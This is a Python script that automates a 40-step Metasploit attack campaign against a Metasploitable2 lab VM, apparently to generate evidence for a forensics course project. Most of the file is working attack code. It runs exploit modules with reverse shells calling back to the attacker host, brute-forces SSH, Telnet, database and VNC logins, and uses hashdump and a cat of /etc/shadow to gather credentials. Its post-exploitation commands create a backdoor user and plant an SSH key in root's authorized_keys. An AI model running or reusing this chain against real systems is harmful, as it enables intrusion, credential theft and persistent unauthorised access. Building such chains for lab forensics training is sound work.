#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Member 1 - Metasploitable2 40-Attack Orchestrator (BALANCED)
Project 11 - Digital Forensics and Incident Investigation After a Simulated Attack

Target: Metasploitable2 @ 192.168.153.136 ONLY.
40 attempts: 12 exploits, 12 brute force, 10 post-exploit, 6 privesc/changes.
Estimated total: 40-50 minutes. Each attack logs to CSV immediately.
"""

import os, sys, csv, json, time, shlex, shutil, signal, hashlib, subprocess
from datetime import datetime
from pathlib import Path

# ---------------------------------------------------------------------------
# CONFIG — BALANCED TIMINGS
# ---------------------------------------------------------------------------
KALI_IP         = "192.168.153.129"
INTERFACE       = "eth0"
TARGET_IP       = "192.168.153.136"
MSF_BIN         = "msfconsole"
TCPDUMP_BIN     = "tcpdump"
BASE_OUT        = Path("/home/kali/projectv1/metasploitable2_40attacks")

EXPLOIT_TIMEOUT = 180
BRUTE_TIMEOUT   = 150
POST_TIMEOUT    = 90
SESSION_WAIT    = 30
POST_DELAY      = 4
BETWEEN_ATTACKS = 5

FORENSIC_USER   = "forensic_evidence"
FORENSIC_PASS   = "Password123!"

# ============================================================
# GROUP 1: Direct Exploits (12)
# ============================================================
EXPLOITS = [
    {"id":"E01","key":"vsftpd","module":"exploit/unix/ftp/vsftpd_234_backdoor","port":21,"check":False,"payload":None,"notes":"vsftpd backdoor"},
    {"id":"E02","key":"unreal_ircd","module":"exploit/unix/irc/unreal_ircd_3281_backdoor","port":6667,"check":False,"payload":"cmd/unix/reverse","notes":"UnrealIRCd backdoor"},
    {"id":"E03","key":"samba","module":"exploit/multi/samba/usermap_script","port":445,"check":True,"payload":"cmd/unix/reverse","notes":"Samba usermap_script"},
    {"id":"E04","key":"php_cgi","module":"exploit/multi/http/php_cgi_arg_injection","port":80,"check":True,"payload":"php/meterpreter/reverse_tcp","notes":"PHP-CGI injection"},
    {"id":"E05","key":"distcc","module":"exploit/unix/misc/distcc_exec","port":3632,"check":False,"payload":"cmd/unix/reverse","notes":"distcc exec"},
    {"id":"E06","key":"java_rmi","module":"exploit/multi/misc/java_rmi_server","port":1099,"check":True,"payload":"java/meterpreter/reverse_tcp","notes":"Java RMI RCE"},
    {"id":"E07","key":"postgres","module":"exploit/linux/postgres/postgres_payload","port":5432,"check":False,"payload":"linux/x86/meterpreter/reverse_tcp","notes":"PostgreSQL payload"},
    {"id":"E08","key":"tomcat_deploy","module":"exploit/multi/http/tomcat_mgr_deploy","port":8180,"check":True,"payload":"java/meterpreter/reverse_tcp","notes":"Tomcat deploy"},
    {"id":"E09","key":"proftpd","module":"exploit/unix/ftp/proftpd_modcopy_exec","port":2121,"check":True,"payload":"cmd/unix/reverse","notes":"ProFTPD modcopy"},
    {"id":"E10","key":"tomcat_upload","module":"exploit/multi/http/tomcat_mgr_upload","port":8180,"check":True,"payload":"java/meterpreter/reverse_tcp","notes":"Tomcat upload"},
    {"id":"E11","key":"java_rmi_alt","module":"exploit/multi/misc/java_rmi_server","port":1099,"check":True,"payload":"java/shell/reverse_tcp","notes":"Java RMI retry"},
    {"id":"E12","key":"samba_alt","module":"exploit/multi/samba/usermap_script","port":139,"check":True,"payload":"cmd/unix/reverse","notes":"Samba retry"},
]

# ============================================================
# GROUP 2: Brute Force (12)
# ============================================================
BRUTES = [
    {"id":"B01","key":"ssh_msfadmin","module":"auxiliary/scanner/ssh/ssh_login","port":22,"extra":{"USERNAME":"msfadmin","PASS_FILE":"big"},"notes":"SSH msfadmin"},
    {"id":"B02","key":"ssh_root","module":"auxiliary/scanner/ssh/ssh_login","port":22,"extra":{"USERNAME":"root","PASS_FILE":"big"},"notes":"SSH root"},
    {"id":"B03","key":"ssh_admin","module":"auxiliary/scanner/ssh/ssh_login","port":22,"extra":{"USERNAME":"admin","PASS_FILE":"big"},"notes":"SSH admin"},
    {"id":"B04","key":"ssh_userlist","module":"auxiliary/scanner/ssh/ssh_login","port":22,"extra":{"USER_FILE":"users","PASS_FILE":"big"},"notes":"SSH userlist"},
    {"id":"B05","key":"telnet_msfadmin","module":"auxiliary/scanner/telnet/telnet_login","port":23,"extra":{"USERNAME":"msfadmin","PASS_FILE":"big"},"notes":"Telnet msfadmin"},
    {"id":"B06","key":"telnet_root","module":"auxiliary/scanner/telnet/telnet_login","port":23,"extra":{"USERNAME":"root","PASS_FILE":"big"},"notes":"Telnet root"},
    {"id":"B07","key":"mysql_root_blank","module":"auxiliary/scanner/mysql/mysql_login","port":3306,"extra":{"USERNAME":"root","BLANK_PASSWORDS":"true"},"notes":"MySQL root blank"},
    {"id":"B08","key":"mysql_root_pass","module":"auxiliary/scanner/mysql/mysql_login","port":3306,"extra":{"USERNAME":"root","PASS_FILE":"big"},"notes":"MySQL root"},
    {"id":"B09","key":"postgres_postgres","module":"auxiliary/scanner/postgres/postgres_login","port":5432,"extra":{"USERNAME":"postgres","PASS_FILE":"big"},"notes":"PostgreSQL"},
    {"id":"B10","key":"postgres_blank","module":"auxiliary/scanner/postgres/postgres_login","port":5432,"extra":{"USERNAME":"postgres","BLANK_PASSWORDS":"true"},"notes":"PostgreSQL blank"},
    {"id":"B11","key":"vnc_noauth","module":"auxiliary/scanner/vnc/vnc_none_auth","port":5900,"extra":{},"notes":"VNC no-auth"},
    {"id":"B12","key":"vnc_brute","module":"auxiliary/scanner/vnc/vnc_login","port":5900,"extra":{"PASS_FILE":"big"},"notes":"VNC brute"},
]

# ============================================================
# GROUP 3: Post-Exploitation (10)
# ============================================================
POST = [
    {"id":"P01","key":"hashdump","module":"post/linux/gather/hashdump","notes":"Hashdump"},
    {"id":"P02","key":"enum_system","module":"post/linux/gather/enum_system","notes":"Enum system"},
    {"id":"P03","key":"enum_configs","module":"post/linux/gather/enum_configs","notes":"Enum configs"},
    {"id":"P04","key":"enum_network","module":"post/linux/gather/enum_network","notes":"Enum network"},
    {"id":"P05","key":"local_suggester","module":"post/multi/recon/local_exploit_suggester","notes":"Local suggester"},
    {"id":"P06","key":"ssh_creds","module":"post/multi/gather/ssh_creds","notes":"SSH creds"},
    {"id":"P07","key":"hashdump_retry","module":"post/linux/gather/hashdump","notes":"Hashdump retry"},
    {"id":"P08","key":"enum_system_retry","module":"post/linux/gather/enum_system","notes":"Enum system retry"},
    {"id":"P09","key":"enum_configs_retry","module":"post/linux/gather/enum_configs","notes":"Enum configs retry"},
    {"id":"P10","key":"local_suggester_retry","module":"post/multi/recon/local_exploit_suggester","notes":"Local suggester retry"},
]

# ============================================================
# GROUP 4: Privesc + Changes (6)
# ============================================================
MANUAL = [
    {"id":"R01","key":"privesc_sudo","cmd":"sudo -l; find / -perm -4000 -type f 2>/dev/null; cat /etc/crontab","notes":"sudo + SUID + cron"},
    {"id":"R02","key":"privesc_nmap","cmd":"nmap --interactive; !sh","notes":"SUID nmap privesc"},
    {"id":"R03","key":"change_user","cmd":f"useradd -m -s /bin/bash {FORENSIC_USER}; echo '{FORENSIC_USER}:{FORENSIC_PASS}' | chpasswd; id {FORENSIC_USER}","notes":"Create forensic user"},
    {"id":"R04","key":"change_marker","cmd":"echo 'EXPLOITED_BY_MEMBER1' > /tmp/forensic_marker.txt; cat /tmp/forensic_marker.txt","notes":"Marker file"},
    {"id":"R05","key":"change_sshkey","cmd":"mkdir -p /root/.ssh; echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC_kali_key' >> /root/.ssh/authorized_keys; cat /root/.ssh/authorized_keys","notes":"SSH key persistence"},
    {"id":"R06","key":"nfs_write","cmd":"mkdir -p /mnt/nfs_msf; mount -t nfs 192.168.153.136:/ /mnt/nfs_msf; echo 'NFS_MARKER' > /mnt/nfs_msf/tmp/nfs_marker.txt; umount /mnt/nfs_msf","notes":"NFS write test"},
]

ATTACKS = []
for e in EXPLOITS: ATTACKS.append({**e, "phase":"exploit"})
for b in BRUTES:   ATTACKS.append({**b, "phase":"brute"})
for p in POST:     ATTACKS.append({**p, "phase":"post"})
for m in MANUAL:   ATTACKS.append({**m, "phase":"manual"})

# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------
def ts(): return datetime.now().strftime("%Y%m%d_%H%M%S")
def iso(): return datetime.now().isoformat(timespec="seconds")
def log(m, p="[*]"): print(f"{p} {m}", flush=True)
def die(m): print(f"[!] FATAL: {m}", file=sys.stderr); sys.exit(1)

def sha256_file(p):
    h = hashlib.sha256()
    with open(p, "rb") as f:
        for c in iter(lambda: f.read(1 << 20), b""): h.update(c)
    return h.hexdigest()

def run(cmd, timeout=None):
    try:
        r = subprocess.run(cmd, shell=isinstance(cmd, str),
                           capture_output=True, text=True, timeout=timeout)
        return r.returncode, r.stdout or "", r.stderr or ""
    except subprocess.TimeoutExpired:
        return 124, "", "TIMEOUT"

def preflight():
    log("Preflight safety checks", "[*]")
    if os.geteuid() != 0:
        die("root required. Use: sudo python3 ...")
    for b in (MSF_BIN, TCPDUMP_BIN):
        if not shutil.which(b):
            die(f"{b} not found in PATH")
    rc, out, _ = run(["ip", "-4", "-o", "addr", "show", INTERFACE])
    if KALI_IP not in out:
        die(f"{INTERFACE} does not carry {KALI_IP}")
    rc, _, _ = run(["ping", "-c", "1", "-W", "2", TARGET_IP])
    if rc != 0:
        die(f"Target {TARGET_IP} unreachable. Is Metasploitable2 up?")
    log(f"OK: root, tools, {INTERFACE}={KALI_IP}, target {TARGET_IP} reachable", "[+]")

class Capture:
    def __init__(self, out, target_ip):
        self.out = out; self.target_ip = target_ip; self.proc = None
    def start(self):
        log(f"tcpdump -> {self.out.name}", "[*]")
        self.proc = subprocess.Popen(
            [TCPDUMP_BIN, "-i", INTERFACE, "-n", "-s", "0", "-w", str(self.out),
             f"host {self.target_ip}"],
            stdout=subprocess.DEVNULL, stderr=subprocess.PIPE, text=True)
        time.sleep(2)
        if self.proc.poll() is not None:
            die("tcpdump failed to start")
        log(f"tcpdump PID {self.proc.pid} running", "[+]")
    def stop(self):
        if self.proc and self.proc.poll() is None:
            log("Stopping tcpdump...", "[*]")
            self.proc.send_signal(signal.SIGINT)
            try: self.proc.wait(10)
            except subprocess.TimeoutExpired: self.proc.kill()
            log("tcpdump stopped", "[+]")

def make_wordlists(rd):
    wl = rd / "wordlists"; wl.mkdir(exist_ok=True)
    common = ["msfadmin","password","123456","root","admin","tomcat","postgres",
              "msfadmin123","Password123!","toor","letmein","qwerty","user",
              "service","test","guest","master","manager","oracle","mysql"]
    big = []
    for base in common:
        big.append(base)
        for suffix in ["1","12","123","1234","2024","2025","!","@","#"]:
            big.append(base + suffix)
    (wl / "big.txt").write_text("\n".join(big[:500]))
    (wl / "users.txt").write_text("msfadmin\nroot\nadmin\nuser\ntomcat\npostgres\nmysql\noracle\n")
    return wl

def make_rc_exploit(atk, do_check, log_path):
    lines = [
        "setg ConsoleLogging true",
        f"spool {shlex.quote(str(log_path))}",
        f"setg LHOST {KALI_IP}", "setg LPORT 4444",
        "setg ExitOnSession false",
        f"use {atk['module']}",
        f"set RHOSTS {TARGET_IP}",
    ]
    if atk.get("port"): lines.append(f"set RPORT {atk['port']}")
    if atk.get("payload"): lines.append(f"set PAYLOAD {atk['payload']}")
    if do_check and atk.get("check"):
        lines.append("check")
    lines += ["run -j", f"sleep {SESSION_WAIT}", "sessions -l"]
    post_cmds = [
        "id", "uname -a", "hostname", "cat /etc/issue",
        "cat /etc/passwd", "cat /etc/shadow",
        "netstat -antp", "ps aux",
        "find / -perm -4000 -type f 2>/dev/null",
        f"useradd -m -s /bin/bash {FORENSIC_USER} 2>/dev/null",
        f"echo '{FORENSIC_USER}:{FORENSIC_PASS}' | chpasswd 2>/dev/null",
        "echo 'EXPLOITED_BY_MEMBER1' > /tmp/forensic_marker.txt",
        "cat /tmp/forensic_marker.txt",
        "mkdir -p /root/.ssh",
        "echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC_kali_key' >> /root/.ssh/authorized_keys",
        "cat /root/.ssh/authorized_keys",
    ]
    for c in post_cmds:
        lines.append(f"sessions -C '{c}' -i 1")
        lines.append(f"sleep {POST_DELAY}")
    lines += ["sessions -l", "spool off", "exit -y"]
    return "\n".join(lines) + "\n"

def make_rc_brute(atk, wl, log_path):
    lines = [
        "setg ConsoleLogging true",
        f"spool {shlex.quote(str(log_path))}",
        f"use {atk['module']}",
        f"set RHOSTS {TARGET_IP}",
        f"set RPORT {atk['port']}",
        "set STOP_ON_SUCCESS false",
        "set VERBOSE true",
        "set THREADS 4",
    ]
    extra = dict(atk.get("extra", {}))
    if extra.get("PASS_FILE") == "big":
        extra["PASS_FILE"] = str(wl / "big.txt")
    if extra.get("USER_FILE") == "users":
        extra["USER_FILE"] = str(wl / "users.txt")
    for k, v in extra.items():
        lines.append(f"set {k} {v}")
    lines += ["run", "spool off", "exit -y"]
    return "\n".join(lines) + "\n"

def make_rc_post(atk, log_path):
    return "\n".join([
        "setg ConsoleLogging true",
        f"spool {shlex.quote(str(log_path))}",
        f"use {atk['module']}",
        "set SESSION 1",
        "run", f"sleep {POST_DELAY}",
        "spool off", "exit -y",
    ]) + "\n"

def make_rc_manual(atk, log_path):
    return "\n".join([
        "setg ConsoleLogging true",
        f"spool {shlex.quote(str(log_path))}",
        "sessions -l",
        f"sessions -C '{atk['cmd']}' -i 1",
        f"sleep {POST_DELAY}",
        "sessions -l",
        "spool off", "exit -y",
    ]) + "\n"

def parse(con):
    t = con.read_text(errors="ignore") if con.exists() else ""
    low = t.lower()
    return {
        "session": "session" in low and ("command shell" in low or "meterpreter" in low or "shell session" in low),
        "vuln": "vulnerable" in low or "appears to be vulnerable" in low,
        "creds": "successful login" in low or ("password" in low and "found" in low),
        "tail": t[-3000:],
    }

FIELDS = ["id", "phase", "key", "module", "port", "start", "end", "duration",
          "check_result", "launched", "session", "success", "notes"]

def write_csv(p, rows):
    with open(p, "w", newline="") as f:
        w = csv.DictWriter(f, fieldnames=FIELDS, extrasaction="ignore")
        w.writeheader()
        for r in rows:
            w.writerow(r)

# ---------------------------------------------------------------------------
# Runners
# ---------------------------------------------------------------------------
def run_exploit(rd, atk, rows, gt, wl):
    row = {"id": atk["id"], "phase": atk["phase"], "key": atk["key"],
           "module": atk["module"], "port": atk["port"], "check_result": "n/a",
           "launched": False, "session": False, "success": False,
           "notes": atk.get("notes", "")}
    log(f"[{atk['id']}] {atk['module']} -> {TARGET_IP}:{atk['port']}", "[*]")

    row["start"] = iso(); t0 = time.time()
    rc = rd / "rc" / f"{atk['id']}_{atk['key']}.rc"
    con = rd / "console" / f"{atk['id']}_{atk['key']}.txt"
    lg = rd / "logs" / f"{atk['id']}_{atk['key']}.log"

    rc.write_text(make_rc_exploit(atk, atk.get("check", False), lg))
    row["launched"] = True

    with open(con, "w") as fo:
        try:
            subprocess.run([MSF_BIN, "-q", "-r", str(rc)],
                           stdout=fo, stderr=subprocess.STDOUT,
                           timeout=EXPLOIT_TIMEOUT, text=True)
        except subprocess.TimeoutExpired:
            pass

    row["end"] = iso(); row["duration"] = round(time.time() - t0, 1)
    p = parse(con)
    row["session"] = p["session"]; row["success"] = p["session"]
    rows.append(row); write_csv(gt, rows)
    log(f"[{atk['id']}] session={row['session']} dur={row['duration']}s",
        "[+]" if row["success"] else "[-]")
    time.sleep(BETWEEN_ATTACKS)

def run_brute(rd, atk, rows, gt, wl):
    row = {"id": atk["id"], "phase": atk["phase"], "key": atk["key"],
           "module": atk["module"], "port": atk["port"], "check_result": "n/a",
           "launched": False, "session": False, "success": False,
           "notes": atk.get("notes", "")}
    log(f"[{atk['id']}] {atk['module']} -> {TARGET_IP}:{atk['port']}", "[*]")

    row["start"] = iso(); t0 = time.time()
    rc = rd / "rc" / f"{atk['id']}_{atk['key']}.rc"
    con = rd / "console" / f"{atk['id']}_{atk['key']}.txt"
    lg = rd / "logs" / f"{atk['id']}_{atk['key']}.log"

    rc.write_text(make_rc_brute(atk, wl, lg))
    row["launched"] = True

    with open(con, "w") as fo:
        try:
            subprocess.run([MSF_BIN, "-q", "-r", str(rc)],
                           stdout=fo, stderr=subprocess.STDOUT,
                           timeout=BRUTE_TIMEOUT, text=True)
        except subprocess.TimeoutExpired:
            pass

    row["end"] = iso(); row["duration"] = round(time.time() - t0, 1)
    p = parse(con)
    row["session"] = p["session"]
    row["success"] = p["creds"] or p["session"]
    rows.append(row); write_csv(gt, rows)
    log(f"[{atk['id']}] success={row['success']} dur={row['duration']}s",
        "[+]" if row["success"] else "[-]")
    time.sleep(BETWEEN_ATTACKS)

def run_post(rd, atk, rows, gt, wl):
    row = {"id": atk["id"], "phase": atk["phase"], "key": atk["key"],
           "module": atk["module"], "port": "n/a", "check_result": "n/a",
           "launched": False, "session": False, "success": False,
           "notes": atk.get("notes", "")}
    log(f"[{atk['id']}] post {atk['module']}", "[*]")

    row["start"] = iso(); t0 = time.time()
    rc = rd / "rc" / f"{atk['id']}_{atk['key']}.rc"
    con = rd / "console" / f"{atk['id']}_{atk['key']}.txt"
    lg = rd / "logs" / f"{atk['id']}_{atk['key']}.log"

    rc.write_text(make_rc_post(atk, lg))
    row["launched"] = True

    with open(con, "w") as fo:
        try:
            subprocess.run([MSF_BIN, "-q", "-r", str(rc)],
                           stdout=fo, stderr=subprocess.STDOUT,
                           timeout=POST_TIMEOUT, text=True)
        except subprocess.TimeoutExpired:
            pass

    row["end"] = iso(); row["duration"] = round(time.time() - t0, 1)
    p = parse(con); row["success"] = len(p["tail"]) > 200
    rows.append(row); write_csv(gt, rows)
    log(f"[{atk['id']}] ran={row['success']} dur={row['duration']}s",
        "[+]" if row["success"] else "[-]")
    time.sleep(BETWEEN_ATTACKS)

def run_manual(rd, atk, rows, gt, wl):
    row = {"id": atk["id"], "phase": atk["phase"], "key": atk["key"],
           "module": "manual", "port": "n/a", "check_result": "n/a",
           "launched": False, "session": False, "success": False,
           "notes": atk.get("notes", "")}
    log(f"[{atk['id']}] manual: {atk.get('cmd','')[:60]}...", "[*]")

    row["start"] = iso(); t0 = time.time()
    rc = rd / "rc" / f"{atk['id']}_{atk['key']}.rc"
    con = rd / "console" / f"{atk['id']}_{atk['key']}.txt"
    lg = rd / "logs" / f"{atk['id']}_{atk['key']}.log"

    rc.write_text(make_rc_manual(atk, lg))
    row["launched"] = True

    with open(con, "w") as fo:
        try:
            subprocess.run([MSF_BIN, "-q", "-r", str(rc)],
                           stdout=fo, stderr=subprocess.STDOUT,
                           timeout=POST_TIMEOUT, text=True)
        except subprocess.TimeoutExpired:
            pass

    row["end"] = iso(); row["duration"] = round(time.time() - t0, 1)
    p = parse(con); row["success"] = len(p["tail"]) > 200
    rows.append(row); write_csv(gt, rows)
    log(f"[{atk['id']}] documented dur={row['duration']}s", "[+]")
    time.sleep(BETWEEN_ATTACKS)

# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------
def main():
    print("=" * 80)
    print(" Metasploitable2 — 40-Attack BALANCED Orchestrator")
    print(" Estimated: 40-50 minutes. CSV updates after every attack.")
    print("=" * 80)
    preflight()

    rd = BASE_OUT / f"run_{ts()}"
    for s in ("captures", "logs", "rc", "console", "ground_truth",
              "reports", "integrity", "wordlists"):
        (rd / s).mkdir(parents=True, exist_ok=True)
    wl = make_wordlists(rd)

    rows = []
    gt = rd / "ground_truth" / "exploitation_results.csv"
    started_at = iso()

    cap = Capture(rd / "captures" / "attack_traffic.pcap", TARGET_IP)
    cap.start()
    try:
        for atk in ATTACKS:
            log(f"\n--- [{atk['id']}] {atk['phase']}: {atk.get('notes', '')} ---", "[*]")
            if atk["phase"] == "exploit":
                run_exploit(rd, atk, rows, gt, wl)
            elif atk["phase"] == "brute":
                run_brute(rd, atk, rows, gt, wl)
            elif atk["phase"] == "post":
                run_post(rd, atk, rows, gt, wl)
            elif atk["phase"] == "manual":
                run_manual(rd, atk, rows, gt, wl)
    finally:
        cap.stop()

    ended_at = iso()
    total_sec = sum(r.get("duration", 0) for r in rows)
    summary = {
        "project": "Project 11 - Digital Forensics and Incident Investigation",
        "member": "Member 1 - Lab Environment & Incident Simulation",
        "phase": "Metasploitable2 40-Attack BALANCED Exploitation",
        "run_id": rd.name,
        "started_at": started_at, "ended_at": ended_at,
        "total_duration_sec": total_sec,
        "attacker": {"ip": KALI_IP, "interface": INTERFACE},
        "target": {"ip": TARGET_IP, "host": "Metasploitable2"},
        "total_attempts": len(rows),
        "sessions_opened": sum(1 for r in rows if r.get("session")),
        "successful": sum(1 for r in rows if r.get("success")),
        "forensic_user_created": FORENSIC_USER,
        "rows": rows,
        "pcap": "captures/attack_traffic.pcap",
    }
    (rd / "reports" / "attack_summary.json").write_text(json.dumps(summary, indent=2))

    txt = [
        "=" * 80,
        " Metasploitable2 — 40-Attack BALANCED Summary",
        "=" * 80,
        f" Run ID     : {rd.name}",
        f" Target     : {TARGET_IP}",
        f" Started    : {started_at}",
        f" Ended      : {ended_at}",
        f" Total dur  : {total_sec}s ({total_sec/60:.1f} min)",
        f" Total      : {len(rows)} attempts",
        f" Sessions   : {summary['sessions_opened']}",
        f" Successful : {summary['successful']}",
        "",
        f"{'ID':<5}{'Phase':<10}{'Key':<22}{'Port':<6}{'Dur(s)':<8}{'Sess':<6}{'Succ':<6}",
        "-" * 80,
    ]
    for r in rows:
        txt.append(f"{r['id']:<5}{r['phase']:<10}{r['key']:<22}"
                   f"{str(r['port']):<6}{str(r.get('duration','')):<8}"
                   f"{str(r['session']):<6}{str(r['success']):<6}")
    (rd / "reports" / "attack_summary.txt").write_text("\n".join(txt) + "\n")
    print("\n".join(txt))

    manifest = rd / "integrity" / "sha256_manifest.txt"
    lines = [f"# Generated: {iso()}", "# path\tsize\tsha256"]
    for p in sorted(rd.rglob("*")):
        if p.is_file() and p != manifest:
            lines.append(f"{p.relative_to(rd)}\t{p.stat().st_size}\t{sha256_file(p)}")
    manifest.write_text("\n".join(lines) + "\n")
    log(f"\nManifest: {manifest} ({len(lines)-2} files)", "[+]")
    log(f"DONE. Evidence at: {rd}", "[+]")

if __name__ == "__main__":
    main()
